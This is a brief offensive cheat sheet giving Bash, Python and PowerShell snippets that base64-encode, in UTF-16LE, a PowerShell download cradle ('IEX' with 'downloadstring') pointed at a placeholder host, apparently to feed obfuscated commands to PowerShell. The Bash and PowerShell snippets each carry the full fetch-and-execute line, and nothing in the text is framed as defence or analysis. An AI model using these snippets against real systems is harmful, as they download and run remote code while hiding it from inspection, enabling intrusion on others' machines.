# Bash

```
echo -n "IEX ((new-object net.webclient).downloadstring('http://xx.xx.xx.xx:xx/xxx'))" | iconv -t UTF-16LE | base64 -w 0
```

# Python

```
from base64 import b64encode
b64encode('echo blah'.encode('UTF-16LE'))
```

# Powershell

```
$payload = 'IEX ((new-object net.webclient).downloadstring("http://xx.xx.xx.xx:xx/xxx"))'
[System.Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($payload))
```
